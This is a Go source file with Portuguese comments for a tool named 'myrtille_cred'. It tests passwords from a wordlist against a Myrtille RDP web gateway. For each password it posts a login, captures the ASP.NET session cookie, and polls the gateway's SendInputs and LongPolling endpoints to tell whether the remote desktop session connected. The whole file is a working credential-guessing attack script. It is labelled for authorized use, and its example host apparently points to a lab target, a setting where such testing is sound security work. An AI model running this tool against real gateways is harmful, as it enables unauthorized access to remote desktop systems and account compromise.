package main

import (
	"bufio"
	"context"
	"encoding/json"
	"flag"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"strings"
	"time"
)

// myrtille_cred — testa credenciais no gateway Myrtille (uso AUTORIZADO).

type event struct {
	Time     string `json:"time"`
	Type     string `json:"type"`
	Pass     string `json:"pass,omitempty"`
	Cookie   string `json:"cookie,omitempty"`
	Step     string `json:"step,omitempty"`
	Status   int    `json:"status,omitempty"`
	BodyHead string `json:"body_head,omitempty"`
	Result   string `json:"result,omitempty"`
	Message  string `json:"message,omitempty"`
}

var (
	jsonOut bool
	enc     *json.Encoder
)

func emit(e event) {
	e.Time = time.Now().UTC().Format(time.RFC3339)
	if jsonOut {
		enc.Encode(e)
		return
	}
	switch e.Type {
	case "attempt":
		fmt.Printf("\n[*] Testando senha=%q\n", e.Pass)
	case "cookie":
		fmt.Printf("    cookie: %s\n", e.Cookie)
	case "step":
		fmt.Printf("    %-14s HTTP %d  body[0:120]=%q\n", e.Step, e.Status, e.BodyHead)
	case "result":
		fmt.Printf("[RESULT] user/pass => %s\n", e.Result)
	case "summary":
		fmt.Printf("[RESUMO] pass=%q => %s\n", e.Pass, e.Result)
	case "error":
		fmt.Printf("    [!] %s\n", e.Message)
	default:
		fmt.Printf("%s: %s\n", e.Type, e.Message)
	}
}

func main() {
	base := flag.String("base", "", "URL base do gateway Myrtille (ex: http://access.cryoline.hc)")
	server := flag.String("server", "", "alvo RDP (ex: 127.0.0.1)")
	domain := flag.String("domain", "", "dominio")
	user := flag.String("user", "", "usuario")
	pass := flag.String("pass", "", "senha unica a testar")
	passfile := flag.String("passfile", "", "arquivo com uma senha por linha")
	timeout := flag.Duration("timeout", 30*time.Second, "timeout por request")
	flag.BoolVar(&jsonOut, "json", false, "saida NDJSON (um objeto JSON por linha)")

	flag.Usage = func() {
		fmt.Fprintf(os.Stderr, `myrtille_cred - testa credenciais no gateway Myrtille via Default.aspx?auth=1

Faz POST de login, captura o cookie ASP.NET_SessionId, e observa se a
sessao RDP conecta (Type:0 / tela) ou falha (Type:1) via SendInputs e
LongPolling. Uso AUTORIZADO apenas.

Flags:
`)
		flag.PrintDefaults()
		fmt.Fprintf(os.Stderr, `
Exemplo:
  myrtille_cred -base http://access.cryoline.hc -server 127.0.0.1 \
    -domain CORP -user admin -passfile senhas.txt -json
`)
	}
	flag.Parse()

	enc = json.NewEncoder(os.Stdout)

	if *base == "" || *server == "" || *user == "" {
		fmt.Fprintln(os.Stderr, "erro: -base, -server e -user sao obrigatorios")
		flag.Usage()
		os.Exit(2)
	}
	if *pass == "" && *passfile == "" {
		fmt.Fprintln(os.Stderr, "erro: informe -pass ou -passfile")
		flag.Usage()
		os.Exit(2)
	}

	passwords, err := loadPasswords(*pass, *passfile)
	if err != nil {
		fmt.Fprintln(os.Stderr, "erro:", err)
		os.Exit(2)
	}
	if len(passwords) == 0 {
		fmt.Fprintln(os.Stderr, "erro: nenhuma senha para testar")
		os.Exit(2)
	}

	baseURL := strings.TrimRight(*base, "/")

	client := &http.Client{
		Timeout: *timeout,
		Transport: &http.Transport{
			Proxy: http.ProxyFromEnvironment,
		},
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}

	for i, pw := range passwords {
		if i > 0 {
			time.Sleep(1 * time.Second)
		}
		result := testPassword(client, baseURL, *server, *domain, *user, pw, *timeout)
		emit(event{Type: "summary", Pass: pw, Result: result})
	}
}

func loadPasswords(pass, passfile string) ([]string, error) {
	var out []string
	if pass != "" {
		out = append(out, pass)
	}
	if passfile != "" {
		f, err := os.Open(passfile)
		if err != nil {
			return nil, err
		}
		defer f.Close()
		sc := bufio.NewScanner(f)
		sc.Buffer(make([]byte, 0, 1024*1024), 1024*1024)
		for sc.Scan() {
			line := strings.TrimRight(sc.Text(), "\r\n")
			if line != "" {
				out = append(out, line)
			}
		}
		if err := sc.Err(); err != nil {
			return nil, err
		}
	}
	return out, nil
}

func ts() string { return fmt.Sprintf("%d", time.Now().UnixNano()/1e6) }

func head(b []byte, n int) string {
	if len(b) > n {
		b = b[:n]
	}
	return strings.Map(func(r rune) rune {
		if r == '\n' || r == '\r' {
			return ' '
		}
		return r
	}, string(b))
}

// classify decide o veredito a partir de um corpo de SendInputs.
func classify(body []byte) (result string, done bool) {
	s := string(body)
	if strings.Contains(s, `"Type":0`) {
		return "CONNECTED", true
	}
	if strings.Contains(s, `"Type":1`) {
		return "DISCONNECTED", true
	}
	// Corpo grande, nao-JSON => provavelmente dados de imagem (tela).
	if len(body) > 100 {
		trim := strings.TrimSpace(s)
		isJSON := strings.HasPrefix(trim, "{") || strings.HasPrefix(trim, "[")
		if !isJSON && strings.Contains(s, ",") {
			return "CONNECTED", true
		}
	}
	return "", false
}

func doGET(client *http.Client, u, cookie string, timeout time.Duration) (int, []byte, error) {
	ctx, cancel := context.WithTimeout(context.Background(), timeout)
	defer cancel()
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, u, nil)
	if err != nil {
		return 0, nil, err
	}
	if cookie != "" {
		req.Header.Set("Cookie", cookie)
	}
	resp, err := client.Do(req)
	if err != nil {
		return 0, nil, err
	}
	defer resp.Body.Close()
	b, _ := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
	return resp.StatusCode, b, nil
}

func testPassword(client *http.Client, base, server, domain, user, pw string, timeout time.Duration) string {
	emit(event{Type: "attempt", Pass: pw})

	// (1) POST de login.
	form := url.Values{}
	form.Set("__EVENTTARGET", "")
	form.Set("__VIEWSTATE", "")
	form.Set("width", "1024")
	form.Set("height", "768")
	form.Set("hostType", "0")
	form.Set("securityProtocol", "0")
	form.Set("server", server)
	form.Set("domain", domain)
	form.Set("user", user)
	form.Set("password", pw)
	form.Set("connect", "Connect!")

	ctx, cancel := context.WithTimeout(context.Background(), timeout)
	loginURL := base + "/Default.aspx?auth=1"
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, loginURL, strings.NewReader(form.Encode()))
	if err != nil {
		cancel()
		emit(event{Type: "error", Message: "build POST: " + err.Error()})
		return "INCONCLUSIVE"
	}
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	resp, err := client.Do(req)
	if err != nil {
		cancel()
		emit(event{Type: "error", Message: "POST login: " + err.Error()})
		return "INCONCLUSIVE"
	}
	body, _ := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
	resp.Body.Close()
	cancel()

	// Captura cookie ASP.NET_SessionId da resposta do POST (antes do 302).
	var cookie string
	for _, c := range resp.Cookies() {
		if strings.EqualFold(c.Name, "ASP.NET_SessionId") {
			cookie = c.Name + "=" + c.Value
		}
	}
	// fallback: qualquer cookie Set-Cookie se nao achou o esperado.
	if cookie == "" {
		var parts []string
		for _, c := range resp.Cookies() {
			parts = append(parts, c.Name+"="+c.Value)
		}
		cookie = strings.Join(parts, "; ")
	}
	emit(event{Type: "step", Step: "POST login", Status: resp.StatusCode, BodyHead: head(body, 120)})
	emit(event{Type: "cookie", Cookie: cookie})

	if cookie == "" {
		emit(event{Type: "error", Message: "sem cookie de sessao; abortando esta senha"})
		return "INCONCLUSIVE"
	}

	// (2) SendInputs inicial.
	u2 := fmt.Sprintf("%s/SendInputs.aspx?data=FSUinitial&imgIdx=0&latency=0&imgReturn=1&noCache=%s", base, ts())
	if st, b, err := doGET(client, u2, cookie, timeout); err == nil {
		emit(event{Type: "step", Step: "SendInputs", Status: st, BodyHead: head(b, 120)})
		if r, ok := classify(b); ok {
			emit(event{Type: "result", Result: r})
			return r
		}
	} else {
		emit(event{Type: "error", Message: "SendInputs inicial: " + err.Error()})
	}

	// (3) LongPolling.
	u3 := fmt.Sprintf("%s/handlers/LongPollingHandler.ashx?longPollingDuration=6000&imgIdx=0&noCache=%s", base, ts())
	if st, b, err := doGET(client, u3, cookie, timeout); err == nil {
		emit(event{Type: "step", Step: "LongPolling", Status: st, BodyHead: head(b, 120)})
	} else {
		emit(event{Type: "error", Message: "LongPolling: " + err.Error()})
	}

	// (4) Ate 6 iteracoes de SendInputs com ~800ms de intervalo.
	for i := 0; i < 6; i++ {
		if i > 0 {
			time.Sleep(800 * time.Millisecond)
		}
		u := fmt.Sprintf("%s/SendInputs.aspx?data=FSUinitial&imgIdx=0&latency=0&imgReturn=1&noCache=%s", base, ts())
		st, b, err := doGET(client, u, cookie, timeout)
		if err != nil {
			emit(event{Type: "error", Message: fmt.Sprintf("SendInputs#%d: %s", i+1, err.Error())})
			continue
		}
		emit(event{Type: "step", Step: fmt.Sprintf("SendInputs#%d", i+1), Status: st, BodyHead: head(b, 120)})
		if r, ok := classify(b); ok {
			emit(event{Type: "result", Result: r})
			return r
		}
	}

	emit(event{Type: "result", Result: "INCONCLUSIVE"})
	return "INCONCLUSIVE"
}
